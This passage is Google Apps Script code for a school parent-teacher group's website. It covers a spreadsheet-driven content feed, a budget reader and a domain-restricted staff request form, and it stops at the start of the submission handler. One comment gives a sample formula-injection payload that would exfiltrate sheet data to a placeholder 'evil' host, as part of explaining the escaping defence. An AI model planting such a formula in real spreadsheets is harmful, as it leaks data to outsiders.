/**
 * CEPTA website service
 * Marengo Union Elementary CSD #165
 *
 * Does two jobs from one script, through two separate deployments:
 *
 *   A. PUBLIC FEED        Who has access: Anyone
 *      Returns the page content as JSON. The GitHub Pages site fetches it.
 *
 *   B. STAFF REQUEST FORM Who has access: Anyone within <your Workspace>
 *      Serves the purchase-request form. Google forces a district sign-in,
 *      so the submitter's address is verified rather than typed.
 *
 * Both deployments run this same code. Access is NOT enforced by which URL
 * someone happens to open — submitRequest() re-checks the signed-in address
 * on every submission and refuses anything outside ALLOWED_DOMAIN. Deployment
 * A therefore cannot be used to file a request even if someone finds it.
 *
 * SETUP
 *   1. Open the CEPTA content Sheet > Extensions > Apps Script.
 *   2. Paste this file in as Code.gs.
 *   3. Add a second file: File > New > HTML, name it exactly `TicketForm`,
 *      and paste in apps-script/TicketForm.html.
 *   4. Run setupSheet() once and approve the permissions prompt.
 *   5. Create the two deployments described above. Put deployment A's /exec
 *      URL in ENDPOINT and deployment B's in REQUEST_URL in index.html.
 *
 * See README.md for the full runbook.
 */

/* ------------------------------------------------------------------ */
/* Configuration                                                       */
/* ------------------------------------------------------------------ */

/** Only addresses in this domain may file a request. */
var ALLOWED_DOMAIN = 'marengo165.org';

/** Fallback if the Settings tab has no requestEmail row. */
var DEFAULT_REQUEST_EMAIL = 'cepta165@gmail.com';

/**
 * District IT's ticket queue. Every software or subscription request is copied
 * here, because the District buys all software and CEPTA reimburses it.
 */
var IT_EMAIL = 'tickets@marengo165.incidentiq.com';

/** The one category that routes through District IT. */
var SOFTWARE_CATEGORY = 'Software or subscription';

/**
 * CEPTA's real working budget, kept by the treasurer. The site reads it live
 * so nobody has to copy figures twice. Officers can repoint it from the
 * Settings tab (budgetSheetId) without touching this file.
 */
var DEFAULT_BUDGET_SHEET_ID = '1XpnXysBcm1K8z7P-pI0u34q9JqL7yZCz7BXn10zbY7A';

var TABS = {
  SETTINGS:    'Settings',
  SCHOOLS:     'Schools',
  FACTS:       'Quick Facts',
  OFFICERS:    'Officers',
  MEETINGS:    'Meetings',
  EVENTS:      'Events',
  UPDATES:     'Updates',
  FUNDING:     'What We Fund',
  FUNDRAISERS: 'Fundraisers',
  NEW_HERE:    'New Here Panel',
  REQUESTS:    'Requests',
  CLAIMS:      'Classroom Dollar Claims',
  INCOME:      'Budget Income',
  SPENDING:    'Budget Spending',
  ALLOCATION:  'Classroom Dollar Allocation',
  FUNDED:      'Funded Requests'
};

/** Dollars per homeroom student for the Classroom Dollars programme. */
var CLASSROOM_RATE = 6;

var REQUEST_HEADERS = [
  'Ticket', 'Submitted', 'Status', 'Name', 'District Email', 'Reply To',
  'School', 'Grade/Dept', 'Item', 'Vendor', 'Link', 'Price Each', 'Qty',
  'Amount Requested', 'Students Benefiting', 'Justification',
  'Principal', 'Principal Email', 'Principal Approved',
  'Classroom Dollars Used', 'If Approved', 'Category', 'Needed By',
  'One-time/Recurring', 'Notes',
  'Software Name', 'Software Buildings', 'Student Impact', 'Billing',
  'Student Data', 'Sign-in', 'Already In Use', 'Users', 'IT Notified'
];

var CLAIM_HEADERS = [
  'Ticket', 'Submitted', 'Status', 'Name', 'District Email', 'School',
  'Grade/Dept', 'Homeroom Students', 'Allocation', 'Receipts Total',
  'Reimburse', 'Receipts Only Confirmed', 'First Claim Confirmed', 'Notes',
  'Date Paid', 'Check Number'
];

var SEED = {
  'Settings': {
    headers: ['Key', 'Value', 'Notes'],
    rows: [
      ['name',           'CEPTA',                             'The big headline'],
      ['eyebrow',        'Parent & Teacher Organization',     'Small label above the headline'],
      ['tagline',        "We raise money and organize volunteers for every school in District 165 — funding the playgrounds, assemblies, field trips and classroom supplies the district budget doesn't cover.", 'Intro paragraph'],
      ['email',          'cepta165@gmail.com',                'Public contact address shown on the page'],
      ['requestEmail',   'cepta165@gmail.com',                'Where staff purchase requests are sent'],
      ['facebookHandle', 'CePTA165',                          'Text shown for the Facebook link'],
      ['facebookUrl',    'https://www.facebook.com/CePTA165', 'Where the Facebook link goes'],
      ['meetingIntro',   'CEPTA meets in the MCMS library on the same Tuesdays as the Board of Education. Meetings run about an hour. Enter through the main doors and sign in at the office.', 'Paragraph under the Meetings heading'],
      ['requestUrl',     '',                                  'Paste deployment B /exec URL here to link the form from the site'],
      ['requestEmailClassroom', '',                           'Optional separate inbox for classroom dollar claims; blank uses requestEmail'],
      ['budgetStatus',   'live',                              'Set to "live" to show the Budget tab, "off" to hide it.'],
      ['budgetSheetId',  DEFAULT_BUDGET_SHEET_ID,             'ID of the treasurer\'s budget workbook. The site reads it live.'],
      ['budgetSheetUrl', '',                                  'Blank builds the public link from budgetSheetId. Override only if needed.'],
      ['budgetIntro',    '',                                  'Optional replacement for the budget intro paragraph'],
      ['budgetShowBalances', 'yes',                           'Show the checking and savings balances on the site? yes or no.']
    ]
  },
  'Schools': {
    headers: ['Name', 'Level', 'Color Key'],
    rows: [
      ['Locust', 'Elementary',    'locust'],
      ['Grant',  'Intermediate',  'grant'],
      ['MCMS',   'Middle School', 'mcms']
    ]
  },
  'Quick Facts': {
    headers: ['Label', 'Value'],
    rows: [
      ['When',  '4:30 p.m., fourth Tuesdays'],
      ['Where', 'MCMS Library'],
      ['Who',   'Any District 165 family'],
      ['Cost',  'No membership fee']
    ]
  },
  'Officers': {
    headers: ['Role', 'Name', 'Featured'],
    rows: [
      ['President',      'Tanya Varney',      'yes'],
      ['Vice President', 'AnnMarie Miller',   ''],
      ['Vice President', 'Stephanie Swanson', ''],
      ['Secretary',      'Alex Hickey',       ''],
      ['Treasurer',      'Amy While',         '']
    ]
  },
  'Meetings': {
    headers: ['Date', 'Time', 'Note'],
    rows: [
      ['2027-01-26', '4:30 p.m.', ''],
      ['2027-02-23', '4:30 p.m.', ''],
      ['2027-03-23', '4:30 p.m.', ''],
      ['2027-04-27', '4:30 p.m.', ''],
      ['2027-05-25', '4:30 p.m.', '']
    ]
  },
  'Events': {
    headers: ['Date', 'Title', 'Time', 'Location', 'School', 'Description'],
    rows: [
      ['2027-02-13', 'Family Fun Night', '6:00 p.m.', 'MCMS Gym', 'District-wide', 'Games, pizza and a raffle. Everyone welcome.']
    ]
  },
  'Updates': {
    headers: ['Date', 'Title', 'Body'],
    rows: [
      ['2026-12-11', 'New CEPTA page is live', 'Meeting dates, fundraisers and a new request form for staff all live here now.']
    ]
  },
  'What We Fund': {
    headers: ['Item'],
    rows: [
      ['Playground equipment at Locust and Grant'],
      ['Family fun nights'],
      ['Activity days'],
      ['Student agendas'],
      ['Take-home folders'],
      ['School assemblies'],
      ['Field trips'],
      ['Classroom supplies'],
      ['Staff appreciation']
    ]
  },
  'Fundraisers': {
    headers: ['Name', 'Description', 'School'],
    rows: [
      ['Cherrydale',      'Fall catalog sale',         ''],
      ['Butter Braids',   'Frozen pastry sale',        ''],
      ['McScare Night',   "McDonald's fundraiser",     ''],
      ['Art to Remember', 'Student artwork keepsakes', ''],
      ['Boosterthon',     'Pledge-based fun run',      'Locust'],
      ['Bowl-a-thon',     'Sponsored bowling event',   'Grant'],
      ['Color Run',       'Sponsored color run',       'MCMS']
    ]
  },
  'Budget Income': {
    headers: ['Source', 'Amount', 'Date', 'Notes'],
    rows: [
      ['Boosterthon',     '4120', '2026-10-15', 'Locust fun run'],
      ['Color Run',       '2730', '2026-09-26', 'MCMS'],
      ['Cherrydale',      '2090', '2026-10-30', 'Fall catalog'],
      ['Butter Braids',   '1480', '2026-11-14', ''],
      ['Bowl-a-thon',     '1110', '2026-11-07', 'Grant'],
      ['Art to Remember', '595',  '2026-12-01', ''],
      ['McScare Night',   '355',  '2026-10-29', '']
    ]
  },
  'Budget Spending': {
    headers: ['Category', 'Amount', 'School', 'Date', 'Notes'],
    rows: [
      ['Playground',         '3400', 'Grant',         '2026-09-18', 'Gaga ball pit and surfacing'],
      ['Classroom dollars',  '2106', 'District-wide', '2026-12-01', 'Reimbursements paid to date'],
      ['Assemblies',         '1350', 'District-wide', '2026-10-22', 'Author visit'],
      ['Family events',      '985',  'District-wide', '2026-11-20', 'Family fun night'],
      ['Field trips',        '740',  'Locust',        '2026-10-09', ''],
      ['Staff appreciation', '564',  'District-wide', '2026-11-25', '']
    ]
  },
  'Classroom Dollar Allocation': {
    headers: ['School', 'Homeroom Students', 'Claimed To Date'],
    rows: [
      ['Locust', '242', '1044'],
      ['Grant',  '191', '630'],
      ['MCMS',   '232', '432']
    ]
  },
  'Funded Requests': {
    headers: ['Date', 'What', 'School', 'Amount'],
    rows: [
      ['2026-11-18', 'Leveled reader sets for second grade', 'Locust',        '480'],
      ['2026-11-04', 'Gaga ball pit',                        'Grant',         '1250'],
      ['2026-10-22', 'Author visit and assembly',            'District-wide', '900'],
      ['2026-10-14', 'Robotics club parts',                  'MCMS',          '615'],
      ['2026-09-23', 'Indoor recess games',                  'Locust',        '240']
    ]
  },
  'New Here Panel': {
    headers: ['Paragraph'],
    rows: [
      ["You don't need to join anything or bring anything. Sit in, listen, and see what's being planned for your child's building."],
      ["There's no membership fee and no obligation to volunteer afterward. Most people start by helping at one event."]
    ]
  }
};

/* ------------------------------------------------------------------ */
/* Sheet layout: what volunteers see and how it is guarded             */
/* ------------------------------------------------------------------ */

var BUILDINGS = ['Locust', 'Grant', 'MCMS', 'District-wide'];
var STATUSES  = ['New', 'Reviewing', 'Approved', 'Partially approved', 'Declined', 'Purchased', 'Paid'];

/* Left-to-right tab order. Things volunteers touch most come first;
   form submissions land at the far right, out of the way. */
var TAB_ORDER = [
  'Start Here', 'Settings', 'Officers', 'Meetings', 'Events', 'Updates',
  'Quick Facts', 'What We Fund', 'Fundraisers', 'Schools', 'New Here Panel',
  'Budget Income', 'Budget Spending', 'Classroom Dollar Allocation',
  'Funded Requests', 'Requests', 'Classroom Dollar Claims'
];

/* col is 1-based.
   list      -> dropdown, nothing else accepted
   listOpen  -> dropdown, other values still allowed (a building list that
                may grow, for instance)
   date      -> date picker + YYYY-MM-DD display
   checkbox  -> real tick box instead of typing "yes"
   money     -> currency formatting                                        */
var TAB_RULES = {
  'Officers': {
    widths: { 1: 150, 2: 200 },
    rules: [{ col: 3, type: 'checkbox', help: 'Tick ONE officer to feature in the large card.' }]
  },
  'Meetings': {
    widths: { 1: 120, 3: 260 },
    rules: [{ col: 1, type: 'date', help: 'Meeting date. Past meetings disappear from the website on their own.' }]
  },
  'Events': {
    widths: { 1: 120, 2: 220, 6: 320 },
    rules: [
      { col: 1, type: 'date', help: 'Event date. Past events disappear from the website on their own.' },
      { col: 5, type: 'listOpen', values: BUILDINGS, help: 'Which building this is for.' }
    ]
  },
  'Updates': {
    widths: { 1: 120, 2: 240, 3: 420 },
    rules: [{ col: 1, type: 'date', help: 'Date this update was posted.' }]
  },
  'Fundraisers': {
    widths: { 1: 170, 2: 240 },
    rules: [{ col: 3, type: 'listOpen', values: ['', 'Locust', 'Grant', 'MCMS'],
              help: 'Leave blank for district-wide. Otherwise pick the building it supports.' }]
  },
  'Budget Income': {
    widths: { 1: 180, 4: 300 },
    rules: [{ col: 2, type: 'money' }, { col: 3, type: 'date' }]
  },
  'Budget Spending': {
    widths: { 1: 180, 5: 300 },
    rules: [
      { col: 2, type: 'money' },
      { col: 3, type: 'listOpen', values: BUILDINGS },
      { col: 4, type: 'date' }
    ]
  },
  'Classroom Dollar Allocation': {
    widths: { 1: 140 },
    rules: [{ col: 1, type: 'list', values: ['Locust', 'Grant', 'MCMS'] }, { col: 3, type: 'money' }]
  },
  'Funded Requests': {
    widths: { 1: 120, 2: 340 },
    rules: [{ col: 1, type: 'date' }, { col: 3, type: 'listOpen', values: BUILDINGS }, { col: 4, type: 'money' }]
  },
  'Requests': {
    widths: { 1: 150, 9: 220, 16: 320 },
    rules: [{ col: 3, type: 'list', values: STATUSES, help: 'Where this request stands. The website never reads this.' },
            { col: 12, type: 'money' }, { col: 14, type: 'money' }]
  },
  'Classroom Dollar Claims': {
    widths: { 1: 160, 4: 170 },
    rules: [{ col: 3, type: 'list', values: STATUSES, help: 'Where this claim stands. The website never reads this.' },
            { col: 9, type: 'money' }, { col: 10, type: 'money' }, { col: 11, type: 'money' },
            { col: 15, type: 'date', help: 'Fill in when the reimbursement is paid.' }]
  }
};

var START_HERE = [
  ['CEPTA Website Content'],
  [''],
  ['Everything on the CEPTA website comes from this spreadsheet. Type here, and the'],
  ['website updates itself within five minutes.'],
  [''],
  ['TWO RULES'],
  ['1. Do not rename a tab or change a heading in row 1. The website finds things by those names.'],
  ['2. Dates go in the date columns using the little calendar picker. Do not type them as text.'],
  [''],
  ['TO PUBLISH RIGHT AWAY'],
  ['Menu bar: CEPTA Website > Publish changes now. Otherwise changes appear within five minutes.'],
  [''],
  ['WHAT EACH TAB DOES'],
  ['Settings', 'Headline, intro paragraph, contact addresses, form link'],
  ['Officers', 'Names and roles. Tick Featured for the one shown in the big card.'],
  ['Meetings', 'Meeting dates. Past ones vanish from the site automatically.'],
  ['Events', 'The News & Events calendar. Past ones vanish automatically too.'],
  ['Updates', 'Short posts under "What\'s new".'],
  ['Quick Facts', 'The four boxes under the headline.'],
  ['What We Fund', 'The list of things CEPTA pays for.'],
  ['Fundraisers', 'Leave School blank for district-wide.'],
  ['Schools', 'The three buildings. Rarely changes.'],
  ['New Here Panel', 'The two paragraphs beside the meeting list.'],
  ['Budget Income', 'Money in. Drives the Budget tab.'],
  ['Budget Spending', 'Money out. Drives the Budget tab.'],
  ['Classroom Dollar Allocation', 'Students and amount claimed, per building.'],
  ['Funded Requests', 'The approved-requests table.'],
  [''],
  ['THESE TWO FILL THEMSELVES IN'],
  ['Requests', 'Staff funding requests arrive here. Use the Status column to track them.'],
  ['Classroom Dollar Claims', 'Classroom dollar claims arrive here. Date Paid and Check Number are yours to fill in.'],
  [''],
  ['The budget figures are EXAMPLES until someone replaces them. While Settings >'],
  ['budgetStatus says "example", the website shows a notice saying so. Change it to'],
  ['"live" once the real numbers are in.']
];

/* ------------------------------------------------------------------ */
/* One-time setup                                                      */
/* ------------------------------------------------------------------ */

function setupSheet() {
  var ss = SpreadsheetApp.getActiveSpreadsheet();
  var created = [];

  buildStartHere_(ss, created);

  Object.keys(SEED).forEach(function (tabName) {
    if (ss.getSheetByName(tabName)) return;
    var def = SEED[tabName];
    var sheet = ss.insertSheet(tabName);

    writeHeader_(sheet, def.headers);
    if (def.rows.length) {
      sheet.getRange(2, 1, def.rows.length, def.headers.length)
        .setNumberFormat('@')
        .setValues(def.rows);
    }
    dressTab_(sheet, tabName, def.headers.length);
    created.push(tabName);
  });

  if (!ss.getSheetByName(TABS.REQUESTS)) {
    var req = ss.insertSheet(TABS.REQUESTS);
    writeHeader_(req, REQUEST_HEADERS);
    dressTab_(req, TABS.REQUESTS, REQUEST_HEADERS.length);
    created.push(TABS.REQUESTS);
  }

  if (!ss.getSheetByName(TABS.CLAIMS)) {
    var cl = ss.insertSheet(TABS.CLAIMS);
    writeHeader_(cl, CLAIM_HEADERS);
    dressTab_(cl, TABS.CLAIMS, CLAIM_HEADERS.length);
    created.push(TABS.CLAIMS);
  }

  var blank = ss.getSheetByName('Sheet1');
  if (blank && ss.getSheets().length > 1 && blank.getLastRow() === 0) ss.deleteSheet(blank);

  addNotes_(ss);
  orderTabs_(ss);

  SpreadsheetApp.getUi().alert(
    created.length
      ? 'Set up: ' + created.join(', ') +
        '\n\nOpen the "Start Here" tab first.\n\nNext: create the two web app deployments described at the top of Code.gs.'
      : 'Everything already exists. Nothing changed.'
  );
}

function writeHeader_(sheet, headers) {
  sheet.getRange(1, 1, 1, headers.length)
    .setValues([headers])
    .setFontWeight('bold')
    .setBackground('#2d1b5e')
    .setFontColor('#ffffff')
    .setVerticalAlignment('middle');
  sheet.setFrozenRows(1);
  sheet.setRowHeight(1, 34);
}

/**
 * Everything that makes a tab pleasant to work in: dropdowns instead of
 * free text, real tick boxes, date pickers, currency formatting, readable
 * column widths, row banding, and a warning if someone edits row 1 (the
 * script finds columns by their heading, so renaming one breaks the site).
 */
function dressTab_(sheet, tabName, width) {
  var cfg = TAB_RULES[tabName] || {};
  var LAST = 500;

  (cfg.rules || []).forEach(function (r) {
    var range = sheet.getRange(2, r.col, LAST - 1, 1);

    if (r.type === 'checkbox') {
      range.insertCheckboxes();
    } else if (r.type === 'list' || r.type === 'listOpen') {
      range.setDataValidation(
        SpreadsheetApp.newDataValidation()
          .requireValueInList(r.values, true)
          .setAllowInvalid(r.type === 'listOpen')
          .setHelpText(r.help || 'Pick one from the list.')
          .build());
    } else if (r.type === 'date') {
      range.setNumberFormat('yyyy-mm-dd');
      range.setDataValidation(
        SpreadsheetApp.newDataValidation()
          .requireDate()
          .setAllowInvalid(true)
          .setHelpText(r.help || 'Use the calendar picker so the website can read it.')
          .build());
    } else if (r.type === 'money') {
      range.setNumberFormat('$#,##0.00');
    }
  });

  var widths = cfg.widths || {};
  Object.keys(widths).forEach(function (col) {
    sheet.setColumnWidth(parseInt(col, 10), widths[col]);
  });
  for (var c = 1; c <= width; c++) {
    if (!widths[c]) {
      sheet.autoResizeColumn(c);
      if (sheet.getColumnWidth(c) < 90) sheet.setColumnWidth(c, 90);
      if (sheet.getColumnWidth(c) > 420) sheet.setColumnWidth(c, 420);
    }
  }

  try {
    sheet.getRange(2, 1, LAST - 1, width)
      .applyRowBanding(SpreadsheetApp.BandingTheme.LIGHT_GREY, false, false);
  } catch (err) { /* banding already applied */ }

  try {
    sheet.getRange(1, 1, 1, width)
      .protect()
      .setWarningOnly(true)
      .setDescription('Headings are read by the website - renaming one breaks it.');
  } catch (err) { /* protection unavailable on this plan */ }
}

function buildStartHere_(ss, created) {
  if (ss.getSheetByName('Start Here')) return;
  var sheet = ss.insertSheet('Start Here');

  START_HERE.forEach(function (row, i) {
    sheet.getRange(i + 1, 1, 1, Math.max(row.length, 1)).setValues([row.length ? row : ['']]);
  });

  sheet.getRange('A1').setFontSize(20).setFontWeight('bold').setFontColor('#2d1b5e');
  ['A6', 'A10', 'A13', 'A29'].forEach(function (a) {
    sheet.getRange(a).setFontWeight('bold').setFontColor('#6d28d9');
  });
  sheet.getRange(14, 1, 14, 1).setFontWeight('bold');
  sheet.getRange(30, 1, 2, 1).setFontWeight('bold');
  sheet.setColumnWidth(1, 250);
  sheet.setColumnWidth(2, 520);
  sheet.getRange(1, 1, START_HERE.length, 2).setVerticalAlignment('top').setWrap(true);
  sheet.setHiddenGridlines(true);
  created.push('Start Here');
}

function orderTabs_(ss) {
  TAB_ORDER.forEach(function (name, i) {
    var sheet = ss.getSheetByName(name);
    if (!sheet) return;
    ss.setActiveSheet(sheet);
    ss.moveActiveSheet(i + 1);
  });
  var first = ss.getSheetByName('Start Here');
  if (first) ss.setActiveSheet(first);
}

function addNotes_(ss) {
  var settings = ss.getSheetByName(TABS.SETTINGS);
  if (settings) {
    settings.getRange('A1').setNote(
      'Edit values in column B only. Do not rename tabs or headings - the website reads them by name.');
    settings.getRange('B1').setNote(
      'budgetStatus: leave as "example" until real figures are in, then change to "live".');
  }
  var req = ss.getSheetByName(TABS.REQUESTS);
  if (req) {
    req.getRange('C1').setNote(
      'Yours to manage. The website never reads this tab.');
  }
  var claims = ss.getSheetByName(TABS.CLAIMS);
  if (claims) {
    claims.getRange('O1').setNote('Fill in when the reimbursement is paid.');
  }
}

/* ------------------------------------------------------------------ */
/* Reading helpers                                                     */
/* ------------------------------------------------------------------ */

function readRows_(tabName) {
  var sheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName(tabName);
  if (!sheet) return [];

  var values = sheet.getDataRange().getValues();
  if (values.length < 2) return [];

  var headers = values[0].map(function (h) { return String(h).trim(); });

  return values.slice(1).reduce(function (out, row) {
    if (row.every(function (cell) { return String(cell).trim() === ''; })) return out;
    var record = {};
    headers.forEach(function (h, i) {
      if (h) record[h] = typeof row[i] === 'string' ? row[i].trim() : row[i];
    });
    out.push(record);
    return out;
  }, []);
}

function readSettings_() {
  var out = {};
  readRows_(TABS.SETTINGS).forEach(function (r) {
    var key = String(r.Key || '').trim();
    if (key) out[key] = String(r.Value == null ? '' : r.Value);
  });
  return out;
}

function toIsoDate_(value) {
  if (value instanceof Date && !isNaN(value.getTime())) {
    return Utilities.formatDate(value, Session.getScriptTimeZone(), 'yyyy-MM-dd');
  }
  var text = String(value == null ? '' : value).trim();
  if (/^\d{4}-\d{2}-\d{2}$/.test(text)) return text;
  var parsed = new Date(text);
  return isNaN(parsed.getTime())
    ? ''
    : Utilities.formatDate(parsed, Session.getScriptTimeZone(), 'yyyy-MM-dd');
}

function truthy_(value) {
  return /^(yes|y|true|x|1)$/i.test(String(value == null ? '' : value).trim());
}

/* ------------------------------------------------------------------ */
/* Public feed                                                         */
/* ------------------------------------------------------------------ */

function num_(v) {
  var n = parseFloat(String(v == null ? '' : v).replace(/[$,\s]/g, ''));
  return isFinite(n) ? n : 0;
}

/**
 * Reads the treasurer's budget workbook.
 *
 * The workbook is a hand-kept sheet, so this walks it by its section labels
 * in column A ("Income", "Expenses", "Today's Balance") and by the
 * "Total Projected ..." rows in column B, rather than by fixed row numbers.
 * Inserting or reordering line items will not break it. Renaming a section
 * heading will, and the site then falls back to hiding the tab rather than
 * showing half a budget.
 *
 * Layout read: B = line item, C = budgeted, D = actual, E = remaining.
 */
function readLiveBudget_(settings) {
  var id = clean_(settings.budgetSheetId, 120) || DEFAULT_BUDGET_SHEET_ID;
  if (!id) return null;

  var values;
  try {
    values = SpreadsheetApp.openById(id).getSheets()[0]
      .getDataRange().getDisplayValues();
  } catch (err) {
    return null;
  }
  if (!values || !values.length) return null;

  var section = '';
  var income = { budgeted: 0, actual: 0, remaining: 0, items: [] };
  var expenses = { budgeted: 0, actual: 0, remaining: 0, items: [] };
  var balances = [];
  var fundraisers = [];
  var title = clean_(values[0] && values[0][0], 120);

  for (var i = 0; i < values.length; i++) {
    var row = values[i];
    var head = String(row[0] == null ? '' : row[0]).trim();
    var name = String(row[1] == null ? '' : row[1]).trim();

    if (/^income$/i.test(head)) { section = 'income'; continue; }
    if (/^expenses$/i.test(head)) { section = 'expenses'; continue; }
    if (/balance/i.test(head)) { section = 'balance'; }

    // Fundraiser totals sit off to the right, outside the two main sections.
    var fName = String(row[7] == null ? '' : row[7]).trim();
    if (fName && !/fundraiser totals/i.test(fName) && String(row[8] || '').trim()) {
      fundraisers.push({ name: fName, amount: num_(row[8]) });
    }

    if (!name) continue;

    if (section === 'balance') {
      balances.push({ label: name, amount: num_(row[2]) });
      continue;
    }
    if (section !== 'income' && section !== 'expenses') continue;

    var entry = {
      name: name,
      budgeted: num_(row[2]),
      actual: num_(row[3]),
      remaining: num_(row[4])
    };
    var bucket = section === 'income' ? income : expenses;

    if (/^total\b/i.test(name)) {
      bucket.budgeted = entry.budgeted;
      bucket.actual = entry.actual;
      bucket.remaining = entry.remaining;
      continue;
    }
    if (/^\*/.test(name)) continue;              // footnote row
    if (!entry.budgeted && !entry.actual) continue;
    bucket.items.push(entry);
  }

  if (!income.items.length && !expenses.items.length) return null;

  return {
    title: title,
    income: income,
    expenses: expenses,
    balances: balances,
    fundraisers: fundraisers
  };
}

function buildBudget_(settings) {
  var requested = String(settings.budgetStatus || 'off').toLowerCase();
  var sheetId = clean_(settings.budgetSheetId, 120) || DEFAULT_BUDGET_SHEET_ID;
  var sheetUrl = clean_(settings.budgetSheetUrl, 300) ||
    (sheetId ? 'https://docs.google.com/spreadsheets/d/' + sheetId + '/edit?usp=sharing' : '');

  var empty = { status: 'off', sheetUrl: sheetUrl, intro: '', showBalances: false,
                title: '', income: null, expenses: null, balances: [], fundraisers: [] };

  if (requested !== 'live') return empty;

  var live = readLiveBudget_(settings);
  if (!live) return empty;                        // unreadable: hide, don't half-show

  return {
    status: 'live',
    asOf: Utilities.formatDate(new Date(), Session.getScriptTimeZone(), 'yyyy-MM-dd'),
    sheetUrl: sheetUrl,
    intro: clean_(settings.budgetIntro, 600),
    showBalances: !/^(no|false|off)$/i.test(String(settings.budgetShowBalances || 'yes').trim()),
    title: live.title,
    income: live.income,
    expenses: live.expenses,
    balances: live.balances,
    fundraisers: live.fundraisers
  };
}

function buildPayload() {
  var settings = readSettings_();

  return {
    updated: Utilities.formatDate(new Date(), Session.getScriptTimeZone(), 'yyyy-MM-dd'),
    source: 'sheet',
    requestUrl: settings.requestUrl || '',
    org: {
      name:           settings.name || 'CEPTA',
      eyebrow:        settings.eyebrow || '',
      tagline:        settings.tagline || '',
      email:          settings.email || '',
      facebookHandle: settings.facebookHandle || '',
      facebookUrl:    settings.facebookUrl || ''
    },
    meetingIntro: settings.meetingIntro || '',
    schools: readRows_(TABS.SCHOOLS).map(function (r) {
      return { name: String(r.Name || ''), level: String(r.Level || ''), key: String(r['Color Key'] || '') };
    }),
    facts: readRows_(TABS.FACTS).map(function (r) {
      return { label: String(r.Label || ''), value: String(r.Value || '') };
    }),
    officers: readRows_(TABS.OFFICERS)
      .filter(function (r) { return String(r.Name || '').trim(); })
      .map(function (r) {
        return { role: String(r.Role || ''), name: String(r.Name || ''), lead: truthy_(r.Featured) };
      }),
    meetings: readRows_(TABS.MEETINGS)
      .map(function (r) {
        return { date: toIsoDate_(r.Date), time: String(r.Time || ''), note: String(r.Note || '') };
      })
      .filter(function (m) { return m.date; }),
    events: readRows_(TABS.EVENTS)
      .map(function (r) {
        return {
          date:        toIsoDate_(r.Date),
          title:       String(r.Title || ''),
          time:        String(r.Time || ''),
          location:    String(r.Location || ''),
          school:      String(r.School || ''),
          description: String(r.Description || '')
        };
      })
      .filter(function (e) { return e.date && e.title; }),
    updates: readRows_(TABS.UPDATES)
      .map(function (r) {
        return { date: toIsoDate_(r.Date), title: String(r.Title || ''), body: String(r.Body || '') };
      })
      .filter(function (u) { return u.title; }),
    newHere: readRows_(TABS.NEW_HERE)
      .map(function (r) { return String(r.Paragraph || '').trim(); })
      .filter(Boolean),
    funding: readRows_(TABS.FUNDING)
      .map(function (r) { return String(r.Item || '').trim(); })
      .filter(Boolean),
    budget: buildBudget_(settings),
    fundraisers: readRows_(TABS.FUNDRAISERS)
      .filter(function (r) { return String(r.Name || '').trim(); })
      .map(function (r) {
        return {
          name:   String(r.Name || ''),
          detail: String(r.Description || ''),
          school: String(r.School || '').trim()
        };
      })
  };
}

/* ------------------------------------------------------------------ */
/* Web app entry point                                                 */
/* ------------------------------------------------------------------ */

function doGet(e) {
  var page = (e && e.parameter && e.parameter.page) || '';

  if (page === 'request') {
    var requested = (e && e.parameter && e.parameter.type) || '';
    if (requested !== 'classroom' && requested !== 'funding') requested = '';

    var template = HtmlService.createTemplateFromFile('TicketForm');
    template.initialType = requested;

    return template.evaluate()
      .setTitle('Request CEPTA Support')
      .addMetaTag('viewport', 'width=device-width, initial-scale=1')
      .setXFrameOptionsMode(HtmlService.XFrameOptionsMode.DEFAULT);
  }

  var body;
  try {
    var cache = CacheService.getScriptCache();
    body = cache.get('payload');
    if (!body) {
      body = JSON.stringify(buildPayload());
      cache.put('payload', body, 300);
    }
  } catch (err) {
    body = JSON.stringify({ error: String(err && err.message ? err.message : err) });
  }

  return ContentService.createTextOutput(body).setMimeType(ContentService.MimeType.JSON);
}

/* ------------------------------------------------------------------ */
/* Identity                                                            */
/* ------------------------------------------------------------------ */

/**
 * The verified signed-in address, or '' if Google won't tell us.
 * Never trust an address sent from the browser.
 */
function viewerEmail_() {
  try {
    var email = Session.getActiveUser().getEmail();
    return email ? String(email).trim().toLowerCase() : '';
  } catch (err) {
    return '';
  }
}

function inAllowedDomain_(email) {
  return !!email && email.slice(-(ALLOWED_DOMAIN.length + 1)) === '@' + ALLOWED_DOMAIN;
}

/** Called by the form on load, to set the UI only. */
function getViewer() {
  var email = viewerEmail_();
  if (!email) {
    return {
      email: '',
      allowed: false,
      message: 'We can\'t see a district account for this browser. Open the form from the CEPTA page ' +
               'while signed in to your @' + ALLOWED_DOMAIN + ' Google account, or switch accounts and reload.'
    };
  }
  if (!inAllowedDomain_(email)) {
    return {
      email: email,
      allowed: false,
      message: 'This form is limited to @' + ALLOWED_DOMAIN + ' accounts. You are signed in as ' + email +
               '. Switch to your district account and reload this page.'
    };
  }
  return { email: email, allowed: true, message: '' };
}

/* ------------------------------------------------------------------ */
/* Request submission                                                  */
/* ------------------------------------------------------------------ */

function nextTicketId_(sheet, kind) {
  var year = Utilities.formatDate(new Date(), Session.getScriptTimeZone(), 'yyyy');
  var prefix = 'CEPTA-' + (kind || 'REQ') + '-' + year + '-';
  var last = sheet.getLastRow();
  var highest = 0;

  if (last > 1) {
    sheet.getRange(2, 1, last - 1, 1).getValues().forEach(function (row) {
      var m = new RegExp('^' + prefix + '(\\d+)$').exec(String(row[0] || '').trim());
      if (m) highest = Math.max(highest, parseInt(m[1], 10));
    });
  }
  return prefix + ('000' + (highest + 1)).slice(-4);
}

function clean_(value, max) {
  return String(value == null ? '' : value).trim().slice(0, max || 500);
}

/**
 * Neutralise spreadsheet formula injection.
 *
 * Google Sheets evaluates a cell beginning with = + - @ (or a leading tab /
 * carriage return) as a formula. Submitted text is written by appendRow, so
 * without this a teacher could file "=IMPORTXML(\"https://evil/?d=\"&A1)" in a
 * free-text field and have it execute - and exfiltrate the sheet - the moment
 * a CEPTA officer opens the tab. Prefixing with an apostrophe forces Sheets to
 * treat the value as text; the apostrophe is not part of the stored string and
 * is not displayed.
 */
function safeCell_(value) {
  var text = String(value == null ? '' : value);
  return /^[=+\-@\t\r]/.test(text) ? "'" + text : text;
}

function isEmail_(value) {
  return /^[^@\s]+@[^@\s]+\.[^@\s]+$/.test(String(value || '').trim());
}

/**
 * Called from TicketForm.html for BOTH request types.
 *
 * The submitter's address comes from the Google session, never from the
 * payload, so a forged form cannot spoof it. The domain is re-checked here on
 * every submission regardless of which deployment served the page.
 */
function submitRequest(payload) {
  var email = viewerEmail_();
